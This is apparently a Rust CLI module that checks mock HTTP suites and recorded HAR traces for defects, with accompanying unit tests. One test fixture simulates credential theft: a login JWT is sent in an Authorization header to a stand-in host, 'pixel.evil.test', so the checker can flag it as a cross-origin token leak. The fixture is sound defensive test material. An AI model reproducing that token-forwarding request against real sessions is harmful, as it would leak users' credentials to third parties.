//! `ferridriver mock check` — formal verification of in-process mock suites
//! and recorded browser HAR traces via `ferrimock-verify`.

use std::path::Path;
use std::sync::Arc;
use std::time::Instant;

use anyhow::Context as _;
use ferridriver::mock::MockRouter;
use ferrimock::spec::infer::openapi::{OperationTable, parse_openapi};
use ferrimock_verify::{CheckConfig, CheckReport, Verifier, check_har_trace};

use crate::cli::{MockArgs, MockCheckArgs, MockCheckOutputFormat, MockCommand};
use crate::error;

pub(crate) async fn run(args: MockArgs) -> anyhow::Result<()> {
  match args.command {
    MockCommand::Check(check_args) => run_check(&check_args).await,
  }
}

async fn run_check(args: &MockCheckArgs) -> anyhow::Result<()> {
  if args.path.is_none() && args.trace.is_none() {
    return Err(error::usage(
      "mock check requires a mock file/directory path, --trace <HAR>, or both",
    ));
  }

  let mut config = CheckConfig {
    lenient: args.lenient,
    ..CheckConfig::default()
  };
  for rule in &args.accept {
    config.accepted_rules.insert(rule.clone());
  }

  let openapi_tables = load_openapi_tables(&args.openapi)?;
  let mcp_sources = read_text_files(&args.mcp_manifests, "MCP manifest")?;
  let graphql_sources = read_text_files(&args.graphql, "GraphQL SDL")?;

  let router = match &args.path {
    Some(path) => Some(load_mock_router(path).await?),
    None => None,
  };

  let start = Instant::now();
  let mut static_report: Option<CheckReport> = None;
  if let Some(ref router) = router {
    let mut verifier = Verifier::new(router.registry()).with_config(config.clone());
    for table in &openapi_tables {
      verifier = verifier.with_openapi(Arc::clone(table));
    }
    for (path, source) in &mcp_sources {
      verifier = verifier
        .with_mcp_manifest_str(source)
        .with_context(|| format!("parse MCP manifest {}", path.display()))?;
    }
    for (path, source) in &graphql_sources {
      verifier = verifier
        .with_graphql_sdl_str(source)
        .with_context(|| format!("parse GraphQL SDL {}", path.display()))?;
    }
    static_report = Some(verifier.run());
  }

  let mut trace_report: Option<CheckReport> = None;
  if let Some(ref har_path) = args.trace {
    let har_json = std::fs::read_to_string(har_path)
      .with_context(|| format!("read HAR trace {}", har_path.display()))?;
    let owned_empty;
    let registry = if let Some(r) = &router {
      r.registry()
    } else {
      owned_empty = ferrimock::engine::MockRegistry::new();
      &owned_empty
    };
    trace_report = Some(check_har_trace(&har_json, registry, &openapi_tables, &[], &config));
  }

  let report = combine_reports(static_report, trace_report, start, &config);
  let rendered = render_report(&report, args.output_format())?;
  write_output(args.out.as_deref(), &rendered)?;

  if report.is_ok() {
    Ok(())
  } else {
    Err(error::AlreadyReported(ferridriver_test::exit::FAILED).into())
  }
}

async fn load_mock_router(path: &Path) -> anyhow::Result<MockRouter> {
  if !path.exists() {
    return Err(error::usage(format!("mock path {} does not exist", path.display())));
  }
  if path.is_dir() {
    return MockRouter::from_directory(path)
      .await
      .with_context(|| format!("load mock directory {}", path.display()));
  }
  let ext = path
    .extension()
    .and_then(|e| e.to_str())
    .unwrap_or_default()
    .to_ascii_lowercase();
  if ext == "har" {
    return MockRouter::from_har_file(path)
      .await
      .with_context(|| format!("load HAR mocks from {}", path.display()));
  }
  let raw = tokio::fs::read_to_string(path)
    .await
    .with_context(|| format!("read mock file {}", path.display()))?;
  if ext == "json" {
    MockRouter::from_json_str(&raw)
      .await
      .with_context(|| format!("load JSON mocks from {}", path.display()))
  } else {
    MockRouter::from_yaml_str(&raw)
      .await
      .with_context(|| format!("load YAML mocks from {}", path.display()))
  }
}

fn load_openapi_tables(paths: &[std::path::PathBuf]) -> anyhow::Result<Vec<Arc<OperationTable>>> {
  let mut out = Vec::with_capacity(paths.len());
  for path in paths {
    let raw = std::fs::read_to_string(path)
      .with_context(|| format!("read OpenAPI spec {}", path.display()))?;
    let (table, _) = parse_openapi(&raw)
      .with_context(|| format!("parse OpenAPI spec {}", path.display()))?;
    out.push(Arc::new(table));
  }
  Ok(out)
}

fn read_text_files(paths: &[std::path::PathBuf], label: &str) -> anyhow::Result<Vec<(std::path::PathBuf, String)>> {
  let mut out = Vec::with_capacity(paths.len());
  for path in paths {
    let raw = std::fs::read_to_string(path)
      .with_context(|| format!("read {label} {}", path.display()))?;
    out.push((path.clone(), raw));
  }
  Ok(out)
}

fn combine_reports(
  static_report: Option<CheckReport>,
  trace_report: Option<CheckReport>,
  start: Instant,
  config: &CheckConfig,
) -> CheckReport {
  match (static_report, trace_report) {
    (Some(s), None) => s,
    (None, Some(t)) => t,
    (Some(s), Some(t)) => {
      let mut findings = s.findings;
      findings.extend(t.findings);
      let elapsed_ms = u64::try_from(start.elapsed().as_millis()).unwrap_or(u64::MAX);
      CheckReport::from_parts(
        findings,
        s.proved_count + t.proved_count,
        s.bounded_ok_count + t.bounded_ok_count,
        elapsed_ms,
        config,
      )
    },
    (None, None) => CheckReport::from_parts(Vec::new(), 0, 0, 0, config),
  }
}

fn render_report(report: &CheckReport, format: MockCheckOutputFormat) -> anyhow::Result<String> {
  match format {
    MockCheckOutputFormat::Text => Ok(report.render_text()),
    MockCheckOutputFormat::Json => {
      let mut json = report.to_json().context("serialize CheckReport to JSON")?;
      json.push('\n');
      Ok(json)
    },
    MockCheckOutputFormat::Sarif => {
      let mut sarif = report.to_sarif_json().context("serialize CheckReport to SARIF")?;
      sarif.push('\n');
      Ok(sarif)
    },
    MockCheckOutputFormat::Junit => Ok(report.to_junit_xml()),
  }
}

fn write_output(out_path: Option<&Path>, rendered: &str) -> anyhow::Result<()> {
  if let Some(path) = out_path {
    if let Some(parent) = path.parent()
      && !parent.as_os_str().is_empty()
    {
      std::fs::create_dir_all(parent)
        .with_context(|| format!("create parent directory for {}", path.display()))?;
    }
    std::fs::write(path, rendered)
      .with_context(|| format!("write mock check report to {}", path.display()))?;
  } else {
    use std::io::Write as _;
    std::io::stdout()
      .lock()
      .write_all(rendered.as_bytes())
      .context("write mock check report to stdout")?;
  }
  Ok(())
}

#[cfg(test)]
mod tests {
  use clap::Parser as _;
  use serde_json::json;

  use super::*;

  #[test]
  fn cli_parses_mock_check_flags() {
    let cli = crate::cli::Cli::try_parse_from([
      "ferridriver",
      "mock",
      "check",
      "mocks/api.yaml",
      "--trace",
      "session.har",
      "--openapi",
      "openapi.yaml",
      "--format",
      "sarif",
      "--lenient",
      "--accept",
      "V002",
      "--out",
      "report.sarif",
    ])
    .expect("parse mock check");

    assert!(!cli.reads_config());
    assert!(!cli.sweeps_stale_browsers());

    match cli.command {
      crate::cli::Command::Mock(MockArgs {
        command: MockCommand::Check(args),
      }) => {
        assert_eq!(args.path.as_deref(), Some(Path::new("mocks/api.yaml")));
        assert_eq!(args.trace.as_deref(), Some(Path::new("session.har")));
        assert_eq!(args.openapi, vec![std::path::PathBuf::from("openapi.yaml")]);
        assert_eq!(args.output_format(), MockCheckOutputFormat::Sarif);
        assert!(args.lenient);
        assert_eq!(args.accept, vec!["V002".to_owned()]);
        assert_eq!(args.out.as_deref(), Some(Path::new("report.sarif")));
      },
      _ => panic!("expected Mock::Check command"),
    }
  }

  #[tokio::test]
  async fn mock_check_detects_shadowed_and_unsat_mocks_across_formats() {
    let dir = tempfile::tempdir().expect("tempdir");
    let yaml_path = dir.path().join("mocks.yaml");
    std::fs::write(
      &yaml_path,
      r"
mocks:
  - id: broad
    priority: 10
    match:
      method: GET
      url: /api/*
    response:
      status: 200
      body: '{}'
  - id: dead
    priority: 1
    match:
      method: GET
      url: /api/orders
    response:
      status: 200
      body: '{}'
  - id: unsat-mcp
    match:
      method: GET
      url: /mcp
      mcp:
        tool: search
    response:
      status: 200
      body: '{}'
",
    )
    .expect("write yaml");

    for (fmt, marker) in [
      ("text", "V002"),
      ("json", "\"violatedCount\""),
      ("sarif", "sarif-2.1.0"),
      ("junit", "<failure"),
    ] {
      let out_path = dir.path().join(format!("out.{fmt}"));
      let err = run(MockArgs {
        command: MockCommand::Check(MockCheckArgs {
          path: Some(yaml_path.clone()),
          trace: None,
          openapi: Vec::new(),
          mcp_manifests: Vec::new(),
          graphql: Vec::new(),
          lenient: false,
          accept: Vec::new(),
          format: fmt.to_owned(),
          out: Some(out_path.clone()),
        }),
      })
      .await
      .expect_err("mock check must fail on dead + UNSAT mocks");
      assert!(err.is::<error::AlreadyReported>(), "expected AlreadyReported, got {err:#}");

      let content = std::fs::read_to_string(&out_path).expect("read rendered report");
      assert!(content.contains(marker), "format={fmt} missing {marker}:\n{content}");
    }
  }

  #[tokio::test]
  async fn mock_check_trace_detects_v062_cross_origin_jwt_leak() {
    let dir = tempfile::tempdir().expect("tempdir");
    let har_path = dir.path().join("session.har");
    let jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.\
               eyJzdWIiOiJ1c2VyXzEiLCJyb2xlIjoiYWRtaW4ifQ.\
               dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk";
    let har = json!({
      "log": {
        "version": "1.2",
        "creator": { "name": "ferridriver", "version": "0.9.0" },
        "entries": [
          {
            "startedDateTime": "2026-01-01T00:00:00.000Z",
            "time": 10.0,
            "request": {
              "method": "POST",
              "url": "https://auth.app.test/login",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [],
              "queryString": [],
              "headersSize": -1,
              "bodySize": 0
            },
            "response": {
              "status": 200,
              "statusText": "OK",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [{ "name": "content-type", "value": "application/json" }],
              "content": {
                "size": 120,
                "mimeType": "application/json",
                "text": json!({ "token": jwt }).to_string()
              },
              "redirectURL": "",
              "headersSize": -1,
              "bodySize": 120
            },
            "cache": {},
            "timings": { "send": 0.0, "wait": 10.0, "receive": 0.0 }
          },
          {
            "startedDateTime": "2026-01-01T00:00:01.000Z",
            "time": 5.0,
            "request": {
              "method": "POST",
              "url": "https://pixel.evil.test/event",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [{ "name": "authorization", "value": format!("Bearer {jwt}") }],
              "queryString": [],
              "headersSize": -1,
              "bodySize": 0
            },
            "response": {
              "status": 204,
              "statusText": "No Content",
              "httpVersion": "HTTP/1.1",
              "cookies": [],
              "headers": [],
              "content": { "size": 0, "mimeType": "text/plain", "text": "" },
              "redirectURL": "",
              "headersSize": -1,
              "bodySize": 0
            },
            "cache": {},
            "timings": { "send": 0.0, "wait": 5.0, "receive": 0.0 }
          }
        ]
      }
    });
    std::fs::write(&har_path, har.to_string()).expect("write har");

    let out_path = dir.path().join("trace-report.json");
    let err = run(MockArgs {
      command: MockCommand::Check(MockCheckArgs {
        path: None,
        trace: Some(har_path),
        openapi: Vec::new(),
        mcp_manifests: Vec::new(),
        graphql: Vec::new(),
        lenient: false,
        accept: Vec::new(),
        format: "json".to_owned(),
        out: Some(out_path.clone()),
      }),
    })
    .await
    .expect_err("mock check --trace must fail on V062 JWT leak");
    assert!(err.is::<error::AlreadyReported>());

    let report_json = std::fs::read_to_string(&out_path).expect("read json");
    assert!(report_json.contains("\"V062\""), "{report_json}");
  }
}
